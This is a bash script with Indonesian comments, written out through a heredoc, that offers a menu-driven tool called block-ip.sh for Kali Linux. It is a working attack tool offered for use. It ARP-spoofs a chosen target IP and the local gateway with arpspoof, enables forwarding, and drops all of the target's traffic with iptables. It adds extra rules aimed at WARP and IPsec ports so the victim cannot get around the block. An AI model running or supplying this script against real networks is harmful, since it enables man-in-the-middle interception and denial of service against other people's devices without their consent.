cat > ~/block-ip/block-ip.sh <<'EOF'
#!/bin/bash
# bash, block-ip.sh, Kali Linux, root
# Blokir total 1 IP target (TikTok/IG/FB/WA/YT/ML/FF + WARP)

set -e

if [ "$(id -u)" -ne 0 ]; then
    echo -e "\e[31m[!] Run as root: sudo $0\e[0m"
    exit 1
fi

R='\e[31m'; G='\e[32m'; Y='\e[33m'; B='\e[34m'
M='\e[35m'; C='\e[36m'; W='\e[37m'; N='\e[0m'

banner() {
  cat <<'BANNER'
╔════════════════════════════════════════════════════════════════════════════╗
║                                                                            ║
║        █████   ██       ████    ████   ██  ██        ██████  █████         ║
║        ██  ██  ██      ██  ██  ██  ██  ██ ██           ██    ██  ██        ║
║        ██  ██  ██      ██  ██  ██      ████            ██    ██  ██        ║
║        █████   ██      ██  ██  ██      ███     ████    ██    █████         ║
║        ██  ██  ██      ██  ██  ██      ████            ██    ██            ║
║        ██  ██  ██      ██  ██  ██  ██  ██ ██           ██    ██            ║
║        █████   ██████   ████    ████   ██  ██        ██████  ██            ║
║                                                                            ║
║   ──────────────────────────────────────────────────────────────────────   ║
║                                                                            ║
║   ███  █   █  ███ █  █ █  █  ███  ██  █   █   ██     ███   ██  ███   ██    ║
║   █  █  █ █    █  █ █  █  █ █    █  █ ██  █  █  █    █  █ █  █ █  █ █  █   ║
║   ███    █     █  ██   ████  ██  ████ █ █ █   ██     ███  ████ ███  ████   ║
║   █  █   █     █  █ █  █  █    █ █  █ █  ██  █  █ █  █ █  █  █ █    █  █   ║
║   ███    █    ███ █  █ █  █ ███  █  █ █   █   ██ █   █  █ █  █ █    █  █   ║
║                                                                            ║
╚════════════════════════════════════════════════════════════════════════════╝
BANNER
}

cleanup() {
    echo ""
    echo -e "${Y}[*] Cleaning up rules...${N}"
    pkill arpspoof 2>/dev/null || true
    iptables -F FORWARD 2>/dev/null || true
    iptables -P FORWARD ACCEPT 2>/dev/null || true
    ip6tables -P FORWARD ACCEPT 2>/dev/null || true
    sysctl -w net.ipv6.conf.all.disable_ipv6=0 >/dev/null 2>&1 || true
    echo -e "${G}[+] Done. Target ${W}$TARGET${G} is back online.${N}"
    exit 0
}
trap cleanup INT TERM

main_menu() {
    clear
    banner
    echo ""
    echo -e "${C}╔════════════════════════════════════════════════════════════╗${N}"
    echo -e "${C}║                    MAIN MENU                               ║${N}"
    echo -e "${C}╠════════════════════════════════════════════════════════════╣${N}"
    echo -e "${C}║${N}  ${W}1.${N} ${G}Block Target IP (all apps + WARP)${N}                     ${C}║${N}"
    echo -e "${C}║${N}  ${W}2.${N} ${G}Show current FORWARD rules${N}                             ${C}║${N}"
    echo -e "${C}║${N}  ${W}3.${N} ${R}Exit${N}                                                     ${C}║${N}"
    echo -e "${C}╚════════════════════════════════════════════════════════════╝${N}"
    echo ""
}

main_menu
read -rp "  Select option [1-3]: " OPT

case "$OPT" in
    1)
        echo ""
        echo -e "${Y}  WARNING:${N} Target will be fully isolated from internet."
        echo -e "${Y}  Press Ctrl+C anytime to stop & restore.${N}"
        echo ""
        read -rp "  Press [Enter] to continue..." _
        echo ""
        read -rp "Input IP: " TARGET
        [ -z "$TARGET" ] && { echo -e "${R}[!] IP is empty.${N}"; exit 1; }

        IFACE=$(ip route | awk '/default/ {print $5; exit}')
        GW=$(ip route | awk '/default/ {print $3; exit}')

        [ -z "$IFACE" ] && { echo -e "${R}[!] Default interface not found.${N}"; exit 1; }
        [ -z "$GW" ]    && { echo -e "${R}[!] Gateway not found.${N}"; exit 1; }

        echo ""
        echo -e "${C}[*] Target : ${W}$TARGET${N}"
        echo -e "${C}[*] Gateway: ${W}$GW${N}"
        echo -e "${C}[*] Iface  : ${W}$IFACE${N}"
        echo ""

        iptables -F FORWARD
        iptables -P FORWARD ACCEPT
        ip6tables -P FORWARD DROP 2>/dev/null || true

        sysctl -w net.ipv4.ip_forward=1 >/dev/null
        sysctl -w net.ipv6.conf.all.disable_ipv6=1 >/dev/null
        sysctl -w net.ipv6.conf.default.disable_ipv6=1 >/dev/null
        sysctl -w "net.ipv6.conf.${IFACE}.disable_ipv6=1" >/dev/null 2>&1 || true

        iptables -I FORWARD -s "$TARGET" -j DROP
        iptables -I FORWARD -d "$TARGET" -j DROP

        iptables -I FORWARD -s "$TARGET" -p udp --dport 2408 -j DROP
        iptables -I FORWARD -s "$TARGET" -p udp --dport 500  -j DROP
        iptables -I FORWARD -s "$TARGET" -p udp --dport 4500 -j DROP
        iptables -I FORWARD -s "$TARGET" -d 162.159.192.0/24 -j DROP
        iptables -I FORWARD -s "$TARGET" -d 162.159.193.0/24 -j DROP

        pkill arpspoof 2>/dev/null || true
        arpspoof -i "$IFACE" -t "$TARGET" "$GW" >/dev/null 2>&1 &
        arpspoof -i "$IFACE" -t "$GW" "$TARGET" >/dev/null 2>&1 &

        echo -e "${G}[+] Target ${W}$TARGET${G} is now BLOCKED (all apps + WARP).${N}"
        echo -e "${Y}[+] Press Ctrl+C to stop and restore.${N}"
        echo ""
        while true; do sleep 1; done
        ;;
    2)
        echo ""
        iptables -L FORWARD -n -v --line-numbers
        echo ""
        read -rp "  Press [Enter] to return..." _
        main_menu
        ;;
    3)
        echo -e "${G}Bye.${N}"
        exit 0
        ;;
    *)
        echo -e "${R}[!] Invalid option.${N}"
        sleep 1
        main_menu
        ;;
esac
EOF
